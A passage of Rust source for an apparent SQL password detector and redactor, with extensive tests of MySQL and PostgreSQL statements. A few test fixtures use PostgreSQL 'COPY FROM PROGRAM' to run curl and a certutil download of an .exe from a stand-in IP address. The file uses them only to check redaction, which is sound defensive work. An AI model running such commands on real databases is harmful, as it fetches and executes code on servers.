            .and_then(|k| values.get(k))
            .and_then(literal)
            .and_then(|k| account_name(t, k));
        for &k in &passwords {
            if let Some(j) = values.get(k).and_then(literal) {
                marked.entry(base + j).or_insert((None, who.clone()));
            }
        }
        if !t.get(after).is_some_and(|p| p.is_punct(",")) {
            break;
        }
        i = after + 1;
    }
}

/// Position of a value token → (stored-hash plugin, account).
type Marked = BTreeMap<usize, (Option<String>, Option<String>)>;

/// An account given as an option (`SOURCE_USER = 'x'`, `OPTIONS (user 'x', …)`).
fn option_account(t: &[Token]) -> Option<String> {
    t.iter().enumerate().find_map(|(i, tok)| {
        let option = ["user", "source_user", "master_user"]
            .iter()
            .any(|w| tok.is_word(w));
        let verb = i
            .checked_sub(1)
            .and_then(|k| t.get(k))
            .is_some_and(is_account_verb);
        if !option || verb {
            return None;
        }
        let mut k = i + 1;
        if t.get(k).is_some_and(|p| p.is_punct("=")) {
            k += 1;
        }
        t.get(k)
            .filter(|p| p.kind == TokenKind::String)
            .map(|v| truncate(&v.value, MAX_NAME))
    })
}

fn is_account_verb(t: &Token) -> bool {
    ["create", "alter", "drop", "rename"]
        .iter()
        .any(|w| t.is_word(w))
}

/// The accounts a statement names (`USER x`, `ROLE x`, `FOR x`, a list of them, the grantee
/// of a `GRANT`), with the position from which each holds.
fn account_spans(t: &[Token]) -> Vec<(usize, Option<String>)> {
    let mut out = vec![(0, None)];
    let mut listing = false;
    let mut grant = false;
    let mut start = 0;
    for (i, tok) in t.iter().enumerate() {
        if i == start {
            grant = tok.is_word("grant");
        }
        let verb = i
            .checked_sub(1)
            .and_then(|k| t.get(k))
            .is_some_and(is_account_verb);
        if tok.is_punct(";") {
            listing = false;
            start = i + 1;
            out.push((i + 1, None));
        } else if verb && (tok.is_word("user") || tok.is_word("role")) {
            if !t.get(i + 1).is_some_and(|p| p.is_word("mapping")) {
                out.push((i, account_name(t, i + 1)));
                listing = true;
            }
        } else if tok.is_word("for") || (grant && tok.is_word("to")) {
            out.push((i, account_name(t, i + 1)));
        } else if listing
            && tok.is_punct(",")
            && let Some(name) = account_name(t, i + 1)
        {
            out.push((i, Some(name)));
        }
    }
    out
}

/// The account named most recently before `at`.
fn account_at(spans: &[(usize, Option<String>)], at: usize) -> Option<String> {
    let n = spans.partition_point(|(from, _)| *from <= at);
    n.checked_sub(1)
        .and_then(|k| spans.get(k))
        .and_then(|(_, name)| name.clone())
}

/// Marks the literals of one statement, which starts at token `base` of the text.
fn mark(t: &[Token], base: usize, marked: &mut Marked) {
    let option = option_account(t);
    let accounts = account_spans(t);
    let mut values = Vec::new();
    let mut found = false;
    for (i, tok) in t.iter().enumerate() {
        match intro(tok) {
            Some(Intro::Identified) => {
                values.clear();
                identified(t, i, &mut values);
                for (j, stored) in values.drain(..) {
                    let who = option.clone().or_else(|| account_at(&accounts, i));
                    marked.entry(base + j).or_insert((stored, who));
                    found = true;
                }
            }
            Some(Intro::Password) => {
                if let Some((j, named)) = password(t, i) {
                    let who = named
                        .and_then(|k| account_name(t, k))
                        .or_else(|| option.clone())
                        .or_else(|| account_at(&accounts, i));
                    marked.entry(base + j).or_insert((None, who));
                    found = true;
                }
            }
            None => {}
        }
    }
    inserted(t, base, marked);
    // `… REPLACE 'current password'`.
    if found {
        for (i, tok) in t.iter().enumerate() {
            if tok.is_word("replace") && t.get(i + 1).is_some_and(is_value) {
                let who = account_at(&accounts, i);
                marked.entry(base + i + 1).or_insert((None, who));
            }
        }
    }
}

fn find_at(text: &[u8], dialect: &Dialect, max_tokens: usize, depth: u8) -> Found {
    if !mentions(text) {
        return Found::default();
    }
    let toks = tokenize(text, dialect, max_tokens);
    let t = toks.tokens.as_slice();

    // Position of a value token → (stored-hash plugin, account).
    let mut marked: Marked = BTreeMap::new();
    // One statement at a time: an account named in one says nothing about the next.
    let mut base = 0;
    for statement in t.split(|tok| tok.is_punct(";")) {
        mark(statement, base, &mut marked);
        base += statement.len() + 1;
    }
    // The account of the statement a token is in, for strings that hold statements.
    let accounts = account_spans(t);

    let mut secrets = Vec::new();
    let mut params = 0usize;
    // Strings already read as the continuation of one before them.
    let mut joined_up_to = 0usize;
    for (i, tok) in t.iter().enumerate() {
        let ordinal = params;
        if tok.kind == TokenKind::Param {
            params += 1;
        }
        if i < joined_up_to {
            continue;
        }
        if let Some((stored, who)) = marked.get(&i) {
            let param = (tok.kind == TokenKind::Param).then(|| {
                // `$n` names its parameter; `?` is counted.
                tok.value
                    .strip_prefix('$')
                    .and_then(|n| n.parse::<usize>().ok())
                    .map_or(ordinal, |n| n.saturating_sub(1))
            });
            let variable = is_variable(tok).then(|| tok.value.clone());
            let mut value = Vec::new();
            let mut at = Vec::new();
            if param.is_none() && variable.is_none() {
                for k in std::iter::once(i).chain(continued(text, t, i, dialect)) {
                    let piece = value_of(text, t, k, dialect);
                    if !piece.bytes.is_empty() {
                        at.push(piece.places());
                        value.extend(piece.bytes);
                    }
                    joined_up_to = k + 1;
                }
                if partial(t, i, joined_up_to.saturating_sub(1)) {
                    continue;
                }
            }
            secrets.push(Secret {
                span: tok.span.clone(),
                at,
                scheme: stored
                    .clone()
                    .or_else(|| hash_form(&value).map(str::to_owned)),
                value,
                account: who.clone(),
                param,
                variable,
            });
        } else if tok.kind == TokenKind::String && depth < MAX_DEPTH {
            // A statement or a connection string inside a string.
            let mut inner = value_of(text, t, i, dialect);
            for k in continued(text, t, i, dialect) {
                let piece = value_of(text, t, k, dialect);
                inner.at.pop();
                inner.at.extend(piece.at);
                inner.bytes.extend(piece.bytes);
                joined_up_to = k + 1;
            }
            if !mentions(&inner.bytes) {
                continue;
            }
            let nested = find_at(&inner.bytes, dialect, max_tokens, depth + 1);
            let connections = connection_passwords(&inner.bytes);
            let mut taken = Taken::default();
            for s in nested.secrets.into_iter().chain(connections.secrets) {
                if s.param.is_some() || s.at.iter().any(|r| taken.overlaps(r)) {
                    continue;
                }
                s.at.iter().for_each(|r| taken.add(r));
                secrets.push(Secret {
                    span: tok.span.clone(),
                    at: s.at.iter().map(|r| inner.source(r)).collect(),
                    value: s.value,
                    scheme: s.scheme,
                    account: s.account.or_else(|| account_at(&accounts, i)),
                    param: None,
                    variable: s.variable,
                });
            }
        }
    }
    Found { secrets }
}

#[cfg(test)]
mod tests {
    use proptest::prelude::*;

    use super::*;

    /// (statement, dialect, (account, value, scheme)…)
    type Case = (
        &'static str,
        &'static Dialect,
        &'static [(Option<&'static str>, &'static str, Option<&'static str>)],
    );

    const MY: &Dialect = &Dialect::MYSQL;
    const PG: &Dialect = &Dialect::POSTGRES;

    const CASES: &[Case] = &[
        // A string continued past a comment is one password.
        (
            "ALTER ROLE a PASSWORD 'Half-One' -- x\n 'Half-Two'",
            PG,
            &[(Some("a"), "Half-OneHalf-Two", None)],
        ),
        (
            "SET PASSWORD = 'Half-One' /* x */ 'Half-Two'",
            MY,
            &[(None, "Half-OneHalf-Two", None)],
        ),
        // PostgreSQL does not join across a block comment.
        (
            "ALTER ROLE a PASSWORD 'Half-One' /* x */\n 'Half-Two'",
            PG,
            &[(Some("a"), "Half-One", None)],
        ),
        // Beside one, it is read whole.
        (
            "INSERT INTO t (user, bio, password) VALUES ('a', CONCAT('x','y') || 'z', 'whole')",
            PG,
            &[(Some("a"), "whole", None)],
        ),
        (
            "CREATE USER 'bob'@'%' IDENTIFIED BY 's3cret'",
            MY,
            &[(Some("bob"), "s3cret", None)],
        ),
        (
            "create user if not exists a identified by 'p1', `b`@localhost identified by \"p2\"",
            MY,
            &[(Some("a"), "p1", None), (Some("b"), "p2", None)],
        ),
        (
            "ALTER USER root IDENTIFIED BY 'new' REPLACE 'old'",
            MY,
            &[(Some("root"), "new", None), (Some("root"), "old", None)],
        ),
        (
            "ALTER USER x IDENTIFIED WITH mysql_native_password BY 'pw'",
            MY,
            &[(Some("x"), "pw", None)],
        ),
        (
            "ALTER USER x IDENTIFIED WITH 'caching_sha2_password' AS '$A$005$abc'",
            MY,
            &[(Some("x"), "$A$005$abc", Some("caching_sha2_password"))],
        ),
        (
            "CREATE USER u IDENTIFIED BY PASSWORD '*2470C0C06DEE42FD1618BB99005ADCA2EC9D1E19'",
            MY,
            &[(
                Some("u"),
                "*2470C0C06DEE42FD1618BB99005ADCA2EC9D1E19",
                Some("mysql_native_password"),
            )],
        ),
        (
            "CREATE USER u IDENTIFIED VIA ed25519 USING PASSWORD('a') OR unix_socket",
            MY,
            &[(Some("u"), "a", None)],
        ),
        (
            "GRANT ALL ON *.* TO 'eve'@'%' IDENTIFIED BY 'pw' WITH GRANT OPTION",
            MY,
            &[(Some("eve"), "pw", None)],
        ),
        ("SET PASSWORD = 'abc'", MY, &[(None, "abc", None)]),
        (
            "START REPLICA USER='r' PASSWORD='s'; ALTER USER t IDENTIFIED BY 'v'",
            MY,
            &[(Some("r"), "s", None), (Some("t"), "v", None)],
        ),
        (
            "SET PASSWORD FOR 'bob'@'localhost' = PASSWORD('abc')",
            MY,
            &[(Some("bob"), "abc", None)],
        ),
        (
            "set password for current_user() = 'abc'",
            MY,
            &[(None, "abc", None)],
        ),
        (
            "CHANGE REPLICATION SOURCE TO SOURCE_HOST='10.0.0.1', SOURCE_USER='repl', \
             SOURCE_PASSWORD='r3pl', SOURCE_SSL=0",
            MY,
            &[(Some("repl"), "r3pl", None)],
        ),
        (
            "CHANGE MASTER TO MASTER_PASSWORD='m', MASTER_USER='u'",
            MY,
            &[(Some("u"), "m", None)],
        ),
        (
            "START REPLICA USER='r' PASSWORD='s'",
            MY,
            &[(Some("r"), "s", None)],
        ),
        (
            "CREATE SERVER f FOREIGN DATA WRAPPER mysql OPTIONS (USER 'remote', PASSWORD 'rp')",
            MY,
            &[(Some("remote"), "rp", None)],
        ),
        ("SET PASSWORD = 0x616263", MY, &[(None, "abc", None)]),
        ("SET PASSWORD = 'a''b\\n'", MY, &[(None, "a'b\n", None)]),
        (
            "/*!80000 ALTER USER u IDENTIFIED BY 'in-comment' */",
            MY,
            &[(Some("u"), "in-comment", None)],
        ),
        (
            "PREPARE s FROM 'ALTER USER v IDENTIFIED BY ''deep'''",
            MY,
            &[(Some("v"), "deep", None)],
        ),
        (
            "CREATE TABLE t (id int) CONNECTION='mysql://fed:fpw@10.1.1.1:3306/d/t'",
            MY,
            &[(Some("fed"), "fpw", None)],
        ),
        (
            "ALTER ROLE bob WITH PASSWORD 'pg1'",
            PG,
            &[(Some("bob"), "pg1", None)],
        ),
        (
            "CREATE ROLE \"Adm\" LOGIN ENCRYPTED PASSWORD 'md50123456789abcdef0123456789abcdef'",
            PG,
            &[(
                Some("Adm"),
                "md50123456789abcdef0123456789abcdef",
                Some("md5"),
            )],
        ),
        (
            "SELECT 1; ALTER USER a PASSWORD $$x'y$$; SELECT 2; alter user b password e'\\tq'",
            PG,
            &[(Some("a"), "x'y", None), (Some("b"), "\tq", None)],
        ),
        (
            "DO $f$ BEGIN EXECUTE 'CREATE USER z PASSWORD ''inner'''; END $f$",
            PG,
            &[(Some("z"), "inner", None)],
        ),
        (
            "SELECT dblink_connect('host=10.0.0.9 user=app password=conn1 dbname=x')",
            PG,
            &[(Some("app"), "conn1", None)],
        ),
        (
            "CREATE SUBSCRIPTION s CONNECTION 'postgres://rep:urlpw@h/db' PUBLICATION p",
            PG,
            &[(Some("rep"), "urlpw", None)],
        ),
        (
            "CREATE USER MAPPING FOR bob SERVER s OPTIONS (user 'far', password 'mp')",
            PG,
            &[(Some("far"), "mp", None)],
        ),
        (
            "UPDATE mysql.user SET authentication_string=PASSWORD('h') WHERE user='root'",
            MY,
            &[(Some("root"), "h", None)],
        ),
        // Every escape of an `E'…'` string.
        (
            "SET password = E'\\x26a\\101\\u00e9\\q\\x2'",
            PG,
            &[(None, "&aA\u{e9}q\u{2}", None)],
        ),
        (
            "ALTER ROLE u PASSWORD U&'d\\0061t\\+000061\\\\'",
            PG,
            &[(Some("u"), "data\\", None)],
        ),
        (
            "CREATE USER u PASSWORD u&'d!0061t!!' UESCAPE '!'",
            PG,
            &[(Some("u"), "dat!", None)],
        ),
        (
            "ALTER USER u IDENTIFIED BY _utf8mb4'intro'",
            MY,
            &[(Some("u"), "intro", None)],
        ),
        // `&` and `;` belong to a libpq value.
        (
            "SELECT dblink_connect('host=10.0.0.9 user=app password=a&b;c dbname=x')",
            PG,
            &[(Some("app"), "a&b;c", None)],
        ),
        (
            "CREATE SUBSCRIPTION s CONNECTION 'postgres://h/db?user=r&password=q;1&x=2'",
            PG,
            &[(Some("r"), "q;1", None)],
        ),
        (
            "CREATE TABLE t (i int) CONNECTION='Driver={x y};Server=h;Uid=u;Pwd=a&b c;'",
            MY,
            &[(Some("u"), "a&b c", None)],
        ),
        (
            "SELECT * FROM OPENQUERY(x, 'Data Source=h;Password={p;w}d;User ID=u')",
            MY,
            &[(None, "p;w", None)],
        ),
        // Adjacent literals are one password: PostgreSQL joins them across a new line,
        // MySQL across any space.
        (
            "ALTER ROLE u PASSWORD 'first'\n  'second'",
            PG,
            &[(Some("u"), "firstsecond", None)],
        ),
        (
            "ALTER USER u IDENTIFIED BY 'fir' 'st'",
            MY,
            &[(Some("u"), "first", None)],
        ),
        (
            "INSERT INTO t (user, password) VALUES ('a', 'b'), ('c', MD5('d'))",
            MY,
            &[(Some("a"), "b", None), (Some("c"), "d", None)],
        ),
        (
            "insert into app.users (id, app_passwd, note) values (1, 'zz9', 'x')",
            PG,
            &[(None, "zz9", None)],
        ),
        // A `/` in the password of a URL.
        (
            "COPY t FROM PROGRAM 'curl http://u:p/w@198.51.100.15:80/x@y'",
            PG,
            &[(Some("u"), "p/w", None)],
        ),
        // Every password of one string.
        (
            "COPY t FROM PROGRAM 'curl http://a:one@h1/ && curl http://b:two@h2/ ; x password=3three'",
            PG,
            &[
                (Some("a"), "one", None),
                (Some("b"), "two", None),
                (None, "3three", None),
            ],
        ),
    ];

    /// A ledger that holds every password of `found`.
    fn all_of(found: &Found) -> Reported {
        let mut reported = Reported::default();
        for s in &found.secrets {
            reported.note(&s.value);
        }
        reported
    }

    /// Steps the scans take on `text`.
    fn steps(text: &str) -> u64 {
        STEPS.with(|n| n.set(0));
        let _ = connection_passwords(text.as_bytes());
        let _ = find(text.as_bytes(), MY, 1 << 20);
        STEPS.with(std::cell::Cell::get)
    }

    #[test]
    fn scans_that_start_from_many_places_look_at_each_byte_a_few_times() {
        // Nothing ends the values: each place would be scanned to the end of the text.
        let libpq = format!("host=h ;{}", "password=%;".repeat(4000));
        let cases = [
            libpq.clone(),
            "?password=%".repeat(4000),
            "password={%".repeat(4000),
            format!("password=x;{}", "password=%".repeat(4000)),
            "://a:x/".repeat(4000),
            "identified by 'a' or ".repeat(4000),
        ];
        for text in cases {
            let taken = steps(&text);
            let start: String = text.chars().take(40).collect();
            assert!(
                taken <= 10 * text.len() as u64,
                "{taken} steps for {} bytes of {start}",
                text.len()
            );
        }
        // The counter counts.
        assert!(steps(&libpq) >= libpq.len() as u64 / 2);
    }

    #[test]
    fn a_password_reported_again_is_the_last_to_be_forgotten() {
        let mut reported = Reported::default();
        let note = |r: &mut Reported, i: usize| r.note(format!("Pw-{i}").as_bytes());
        (0..MAX_REPORTED).for_each(|i| note(&mut reported, i));
        note(&mut reported, 0);
        note(&mut reported, MAX_REPORTED);
        assert!(reported.reports(b"Pw-0"));
        assert!(!reported.reports(b"Pw-1"));
    }

    #[test]
    fn every_place_looked_at_counts_towards_the_limit() {
        // Values that are never kept use up the places looked at, as kept ones do.
        let found = |dead: usize| {
            let text = format!("host=h {}password=Sec-19", "password=% ".repeat(dead));
            connection_passwords(text.as_bytes()).secrets.len()
        };
        assert_eq!(found(MAX_IN_ONE_STRING - 1), 1);
        assert_eq!(found(MAX_IN_ONE_STRING), 0);
    }

    #[test]
    fn a_part_of_a_concatenation_is_no_password() {
        for sql in [
            "ALTER ROLE a PASSWORD 'Sec-' || '19'",
            "ALTER ROLE a PASSWORD ('Sec-' :: text) || '19'",
            "CREATE USER a IDENTIFIED BY ('Sec-' + '19')",
            "UPDATE t SET password = x + ('19')",
            "INSERT INTO t (user, password) VALUES ('a', CONCAT('Sec-','19'))",
            "INSERT INTO t (user, password) VALUES ('a', concat_ws('-', upper(x), 'Sec'))",
        ] {
            for dialect in [MY, PG] {
                assert_eq!(find(sql.as_bytes(), dialect, 10_000).secrets, [], "{sql}");
            }
        }
    }

    #[test]
    fn statements_that_set_passwords() {
        for (sql, dialect, want) in CASES {
            let found = find(sql.as_bytes(), dialect, 10_000);
            let got: Vec<(Option<&str>, String, Option<&str>)> = found
                .secrets
                .iter()
                .map(|s| {
                    (
                        s.account.as_deref(),
                        String::from_utf8_lossy(&s.value).into_owned(),
                        s.scheme.as_deref(),
                    )
                })
                .collect();
            let want: Vec<(Option<&str>, String, Option<&str>)> = want
                .iter()
                .map(|(a, v, s)| (*a, (*v).to_owned(), *s))
                .collect();
            assert_eq!(got, want, "{sql}");
            // Nothing of a password is left in the text, and nothing else is touched.
            let reported = all_of(&found);
            let clean = String::from_utf8(found.redact(sql.as_bytes(), &reported)).unwrap();
            assert!(clean.contains("<redacted>"), "{clean}");
            let kept: usize = found
                .secrets
                .iter()
                .flat_map(|s| &s.at)
                .map(|r| r.len())
                .sum();
            let added = clean.matches(REDACTED).count() * REDACTED.len();
            assert_eq!(clean.len(), sql.len() - kept + added, "{clean}");
            // Without a credential event, nothing is cut.
            assert_eq!(
                found.redact(sql.as_bytes(), &Reported::default()),
                sql.as_bytes(),
                "{sql}"
            );
            assert!(
                find(clean.as_bytes(), dialect, 10_000)
                    .secrets
                    .iter()
                    .all(|s| s
                        .value
                        .chunks(REDACTED.len())
                        .all(|c| c == REDACTED.as_bytes())),
                "{clean}"
            );
        }
    }

    #[test]
    fn statements_that_only_speak_of_passwords() {
        for sql in [
            "SELECT user, password, authentication_string FROM mysql.user",
            "SHOW VARIABLES LIKE '%password%'",
            "SELECT password AS 'Password' FROM t",
            "CREATE TABLE t (password text, pw varchar(10) DEFAULT 'x')",
            "SELECT * FROM t WHERE password LIKE 'a%'",
            "SET GLOBAL validate_password.length = 4",
            "SET password_encryption TO scram",
            "ALTER USER x PASSWORD EXPIRE",
            "ALTER ROLE x PASSWORD NULL",
            "CREATE USER u IDENTIFIED BY RANDOM PASSWORD",
            "SELECT 'identified by the police', 'http://example.org/x@y'",
            "SELECT 'http://example.org:8080/x@y'",
            "INSERT INTO t (user, note) VALUES ('a', 'b')",
            "SELECT 'host=h password=$1'",
        ] {
            for dialect in [MY, PG] {
                let found = find(sql.as_bytes(), dialect, 10_000);
                assert!(found.is_empty(), "{sql}: {:?}", found.secrets);
            }
        }
    }

    #[test]
    fn texts_taken_from_a_statement_are_cut() {
        let sql = "SELECT dblink('postgresql://u:s3cretpw@h/db', 'SELECT 1'), 's3cretpw-copy'";
        let found = find(sql.as_bytes(), PG, 100);
        let mut reported = all_of(&found);
        let cut = |v: &str, r: &Reported| found.cut_value(v, PG, 100, r);
        assert_eq!(
            cut("postgresql://u:s3cretpw@h/db", &reported).as_deref(),
            Some("postgresql://u:<redacted>@h/db")
        );
        assert_eq!(cut("s3cretpw", &reported).as_deref(), Some(REDACTED));
        // Not a password read there; not reported: both stay.
        assert_eq!(cut("s3cretpw-copy", &reported), None);
        assert_eq!(cut("host=h password=other", &reported), None);
        assert_eq!(cut("ALTER USER x PASSWORD 'inner'", &reported), None);
        reported.note(b"inner");
        assert_eq!(
            cut("ALTER USER x PASSWORD 'inner'", &reported).as_deref(),
            Some("ALTER USER x PASSWORD '<redacted>'")
        );
        for plain in ["", "h", "/etc/passwd", "postgresql://h/db"] {
            assert_eq!(cut(plain, &reported), None, "{plain}");
        }
    }

    #[test]
    fn only_the_password_is_replaced_in_a_command_line() {
        let sql = "COPY t FROM PROGRAM 'certutil -f http://u:pw9@198.51.100.15/Zx15.exe a.exe'";
        let found = find(sql.as_bytes(), PG, 100);
        assert_eq!(
            String::from_utf8(found.redact(sql.as_bytes(), &all_of(&found))).unwrap(),
            "COPY t FROM PROGRAM 'certutil -f http://u:<redacted>@198.51.100.15/Zx15.exe a.exe'"
        );
    }

    #[test]
    fn a_copy_cut_inside_a_password_shows_no_start_of_it() {
        let mut reported = Reported::default();
        reported.note(b"s3cretpw");
        let cut = b"ALTER USER x IDENTIFIED BY 's3cr";
        let found = find(cut, MY, 100);
        assert_eq!(
            found.redact(cut, &reported),
            b"ALTER USER x IDENTIFIED BY '<redacted>"
        );
        // A whole literal that only starts like one is another password.
        let other = b"ALTER USER x IDENTIFIED BY 's3cr'";
        assert_eq!(find(other, MY, 100).redact(other, &reported), other);
    }

    #[test]
    fn a_variable_is_not_a_password() {
        let tsql = Dialect {
            at_variables: true,
            ..Dialect::MYSQL
        };
        let found = find(b"SET PASSWORD = @p", &tsql, 100);
        assert_eq!(found.secrets[0].variable.as_deref(), Some("@p"));
        assert!(!found.secrets[0].is_written());
        let found = find(b"SELECT 'Server=h;Uid=u;Pwd=@p'", &tsql, 100);
        assert_eq!(found.secrets[0].variable.as_deref(), Some("@p"));
        assert!(found.secrets[0].is_written());
    }

    #[test]
    fn placeholders_are_counted() {
        let found = find(b"SELECT ? FROM u WHERE a=? AND password=?", MY, 100);
        assert_eq!(found.secrets.len(), 1);
        assert_eq!(found.secrets[0].param, Some(2));
        let found = find(b"SELECT 1 WHERE password = $2 AND a = $1", PG, 100);
        assert_eq!(found.secrets[0].param, Some(1));
    }

    #[test]
    fn what_the_token_limit_leaves_unread_is_neither_reported_nor_cut() {
        let sql = b"SELECT 1, 2, 3; ALTER USER a IDENTIFIED BY 'tail'";
        let found = find(sql, MY, 4);
        assert!(found.secrets.is_empty());
        let mut reported = Reported::default();
        reported.note(b"tail");
        assert_eq!(found.redact(sql, &reported), sql);
    }

    proptest! {
        #[test]
        fn any_bytes(data in proptest::collection::vec(any::<u8>(), 0..400), limit in 0usize..64) {
            for dialect in [MY, PG] {
                let mut text = b"ALTER USER x IDENTIFIED BY ".to_vec();
                text.extend_from_slice(&data);
                for t in [data.as_slice(), text.as_slice()] {
                    let found = find(t, dialect, limit);
                    let reported = all_of(&found);
                    let _ = found.redact(t, &reported);
                    let _ = found.cut_value(
                        &String::from_utf8_lossy(t),
                        dialect,
                        limit,
                        &reported,
                    );
                    let _ = connection_passwords(t).redact(t, &reported);
                    for s in &found.secrets {
                        prop_assert!(s.span.end <= t.len() && s.span.start <= s.span.end);
                        for r in &s.at {
                            prop_assert!(r.end <= t.len() && r.start <= r.end);
                        }
                    }
                }
            }
        }

        #[test]
        fn a_password_of_any_characters_is_captured_and_hidden(pw in "[^\\\\']{1,40}") {
            for dialect in [MY, PG] {
                let sql = format!("ALTER USER x IDENTIFIED BY '{pw}'");
                let found = find(sql.as_bytes(), dialect, 1000);
                prop_assert_eq!(found.secrets.len(), 1);
                prop_assert_eq!(&found.secrets[0].value, pw.as_bytes());
                prop_assert_eq!(
                    found.redact(sql.as_bytes(), &all_of(&found)),
                    b"ALTER USER x IDENTIFIED BY '<redacted>'".to_vec()
                );
            }
        }
    }
}
